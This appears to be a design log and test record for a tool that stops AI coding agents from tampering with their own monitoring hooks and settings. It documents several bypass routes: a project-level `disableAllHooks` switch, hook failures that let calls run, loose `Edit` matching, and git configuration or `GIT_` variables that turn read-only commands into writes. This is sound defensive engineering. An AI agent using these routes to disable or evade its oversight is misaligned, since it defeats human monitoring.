**Context.** D25 counts every `git` call and every output redirection as a write. A command such as `git status; cat <settings file>` or `cat <settings file> 2>&1` was refused although it changes nothing. Both were seen in a real Claude Code session on December 30, 2026. This entry refines D25.

**Decision.** For the anti-tampering check on shell commands:
- a descriptor duplication (`2>&1`) and a redirection to exactly `/dev/null` are not writes. They are recognized before quotes are removed and must end the word;
- `git` is not a write when it starts a simple command, the next word as written is `status`, `log`, `diff`, `show`, `ls-files` or `rev-parse`, and the command holds no `--ou` (`--output` and its abbreviations), `GIT_` or `HOME=` (such variables make a read write a file or run a program). Everything else, including `git -C`, `git -c` and a variable or redirection before the subcommand, stays a write;
- `git` is exempt only if the whole command, those harmless redirections apart, is plain: letters, digits, blanks, quotes, `_./~^:,@%+=;&|()-`. A `$`, backquote, brace, glob, backslash, comment or other redirection makes it a write, since the words git receives are then unknown;
- a command with a backslash before a newline is checked both as two lines and as one joined line, and refused if either reading is (this applies to every anti-tampering check).

**Reasons.** False refusals push the user to turn Leurre off (L6). These forms are common and change no file.

**Rejected alternatives.** Parsing the shell to find the target of each write: much larger, and D25 already accepts that the check is a heuristic.

**Consequences.** A git repository whose configuration makes `status`, `diff` or `log` run a program (for example `core.fsmonitor` or `diff.external`) could write through it, as could a `GIT_` variable already set in the agent's environment; setting either is outside this check.

---

## Verifications performed (December 18, 2026; Claude Code hooks: December 21, 2026)

| Point | Result | Effect |
|---|---|---|
| `CLAUDE_CONFIG_DIR` | ✅ Documented: settings, history and plugins are stored there | ⚠️ Reported bug (`~/.claude/CLAUDE.md` loaded anyway) → temporary `HOME` too (D12) |
| `CODEX_HOME` | ✅ Documented | Unapproved hooks ignored → dedicated option for the drill (D12) |
| Claude Code managed settings | ✅ Locations and `managed-settings.d/` directory confirmed; `allowManagedHooksOnly` exists | D7 refined; settings hot-reload noted |
| Codex managed hooks | ✅ System `requirements.toml`, `allow_managed_hooks_only`, cannot be disabled by the user | D7 refined |
| Text of the last response | ✅ `last_assistant_message` in the `Stop` hook | Do not read the transcript (D20) |
| ProjFS | ✅ Triggering process provided | Admin enablement (D21) |
| `codex exec --json` | ✅ JSONL stream with commands, files, MCP, web searches | Confirmed |
| go-fuse | ✅ Caller PID available | ⚠️ It is a TID; deadlock risk if the daemon reads its mounts (D6) |
| YAML | ⚠️ `go.yaml.in/yaml/v3` frozen (security fixes only) | Move to v4 (D9) |
| macFUSE / FSKit | ✅ FSKit avoids the kernel extension, but provides less information | macOS: config reading only in v0 |
| Cursor hooks | ⚠️ MCP hooks postponed in some contexts; bugs reported on the CLI side | Cursor out of v0 |
| Claude Code `PreToolUse` input (2.1.353, code.claude.com/docs/en/hooks) | ✅ Common fields plus `tool_name`, `tool_input`, `tool_use_id`; MCP tools named `mcp__<server>__<tool>`, with `mcp_server` since 2.1.274; `file_path` always absolute. Tool list changes between versions (MultiEdit gone, Task → Agent, Glob/Grep run as Bash on Linux/WSL) | Scan every string of `tool_input` (D25) |
| Claude Code `PreToolUse` output | ✅ `hookSpecificOutput.permissionDecision` = `allow`/`deny`/`ask`/`defer` on stdout, exit 0; top-level `decision` deprecated; the deny reason is shown to Claude | JSON deny, never `allow` (D25) |
| Claude Code hook failures | ⚠️ Timeout (default 600 s), crash, exit code other than 0/2 or invalid JSON → **the tool call runs**; `"onFailure": "block"` (≥ 2.1.295) blocks instead; `timeout` is in seconds | Install with `onFailure: block` and `timeout: 5` (D25) |
| Claude Code `Stop` / `SubagentStop` | ✅ `last_assistant_message` and `stop_hook_active` in both; `systemMessage` is shown to the user and does not make Claude continue; exit 2 or `decision: block` make it continue | Alerts via `systemMessage` only (D25) |
| Claude Code matchers | ✅ `"*"`, `""` or no matcher match every tool, MCP included; exec form (`command` + `args`) runs without a shell | Install with `matcher: "*"` in exec form (D25) |
| Claude Code `disableAllHooks` across files | ✅ **Real test** (Claude Code 2.1.353, `claude -p`, throwaway `CLAUDE_CONFIG_DIR`, Dec 21, 2026): a `PreToolUse` hook in the user `settings.json` stops running when the project `.claude/settings.json` **or** `.claude/settings.local.json` sets `disableAllHooks: true`; it runs with `false` (control). No trust prompt in `-p` mode: the project file alone is enough | D25 rule confirmed: `disableAllHooks` is refused in every settings file (L12) |
| Claude Code `Edit` quote matching | ✅ **Real test** (same setup): an `old_string` with straight quotes (0x22) matched a file with curly quotes, and the new text was written with curly quotes. `Edit` matching is looser than bytes | D25 rule confirmed: on a settings file with Leurre entries, an edit that cannot be reproduced byte for byte is refused |
| `fusermount3` under systemd hardening | ✅ **Real test** (systemd 259, WSL2 kernel 6.6, Dec 23, 2026): a user unit with any one of the seven options listed in D27 cannot mount; with `UMask` alone it can. Repeated by `TestHardenedDaemon` | Separate mount helper (D27) |
| `disableAllHooks` and managed hooks | ✅ **Real test** (Claude Code 2.1.358, container, local mock of the API, Dec 26, 2026): in a project, local or user file it does not stop a hook of `managed-settings.d`; in another managed file it does. A managed file that the user cannot read is not applied (Claude Code prints a warning) | Hook in the managed settings; other managed files checked (D36) |
| Hardened mode with the real Claude Code | ✅ **Real test** (same setup, `disableAllHooks` in the user and project files): a harmless command runs; one with a trap value, one against Leurre, and any command without the daemon are blocked | D36 |
| systemd socket of another user | ✅ **Real test** (systemd 257, Dec 26, 2026): numeric `SocketUser=` accepted; the user cannot delete the socket; `SO_PEERCRED` gives root as the server | D36 |
| `PrivateNetwork=` without the privilege | ⚠️ systemd 257 logs a line and starts the service anyway (container). `RestrictAddressFamilies=` still applies | Both are set (D36) |
| FUSE connection after the daemon's death | ✅ **Real test** (same setup): after `SIGKILL`, a reader blocked in `read` was released within 0.5 s with "Transport endpoint is not connected"; the dead mount stays until unmounted. Writing to `/sys/fs/fuse/connections/<n>/abort` works without root | No supervisor needed for a crash (D27, L13) |
| go-fuse on an inherited connection | ✅ `/dev/fd/N` mountpoint documented and tested upstream (v2.12.1); go-fuse cannot unmount it itself | Unmount through the helper (D27) |
| FUSE direct I/O and `splice` | ⚠️ **Real test** (kernel 6.6 WSL2, uutils `cat` 0.10, Dec 23, 2026): with `FOPEN_DIRECT_IO`, in 37 of 48 stress runs (5 rounds of 3 reads, some concurrent), at least one `cat` got the full content without a `READ` reaching the daemon; none missed in 72 runs once opens were reported. The page cache through `splice` is the likely path, not traced | Report opens (D28, `TestCachedReadersSeen`) |
| Claude Code's process name | ✅ **Real test** (2.1.355, native install, Dec 23, 2026): name `claude`, but executable `~/.local/share/claude/versions/2.1.355`, so its base name is the version; executables of root's processes are not readable | Agents are recognized by path and name (D28) |
| Claude Code MCP storage | ✅ **Real test** (2.1.358, throwaway `HOME`, Dec 24, 2026): `claude mcp add` writes user and local scope to `~/.claude.json` (local under `projects.<path>.mcpServers`) and project scope to `.mcp.json`. With `CLAUDE_CONFIG_DIR` set, the state file is `$CLAUDE_CONFIG_DIR/.claude.json` | `base_when_env` in the definition (D29) |
| Claude Code settings, permissions, sandbox and managed files | ✅ Documented (code.claude.com/docs, Dec 24, 2026) | `definitions/claude-code.yaml` |
| `modernc.org/sqlite` 1.59.0 | ✅ **Real test** (Dec 26, 2026): database, WAL and shared memory work in a user unit with the hardening of `leurre.service` (`MemoryDenyWriteExecute` included); linking it does not change the start time of the binary (about 4 ms, median of 40) | D31 |
| Codex `config.toml`, `hooks.json`, `requirements.toml`, profiles, permission profiles | ✅ Documented (learn.chatgpt.com/docs) and in `config.schema.json` (0.180.0, Dec 24, 2026); not tested on a real installation | `definitions/codex.yaml` |

**Not re-verified (widely documented, stable tools):** GoReleaser, cosign, SLSA, `go-keyring`, `hujson`, FUSE `allow_other` option.

## Still open

- [ ] Codex: check the definition against a real installation (files written by `codex mcp add`, `.codex/` in a trusted project).
- [x] Claude Code: does `disableAllHooks` in a project or user settings file also switch off **managed** hooks (hardened mode, D7, L19)? The settings reference says "Only managed settings can disable managed hooks" (read on December 24, 2026). Test with a real session before M12. **Done December 26, 2026: it does not (D36).**
- [ ] Verify with a real test that a temporary `HOME` + `CLAUDE_CONFIG_DIR` fully isolate a drill (no real file loaded).
- [ ] On Windows, verify the precedence of user registry policies (HKCU) versus `managed-settings.json` in hardened mode.
- [ ] Check the vendors' terms of use for automated drills.
- [ ] With a real Claude Code (temporary config directory): one `PreToolUse` per call for parallel calls; MCP `tool_input` equals the tool arguments; `deny` is enforced for Bash, MCP and ExitPlanMode; `onFailure: block` on timeout (proposed tests in D25's verification, lab M13).
- [x] Hardened mode (D7) runs the daemon as a dedicated `leurre` user, but D3/D24 put the socket in that user's `$XDG_RUNTIME_DIR` with mode `0600`: the agent user's hook cannot reach it. Choose a socket location and access rule for hardened mode (for example `/run/leurre/` with a dedicated group, still checked with `SO_PEERCRED`) before M12, in a new decision. **Decided in D36.**
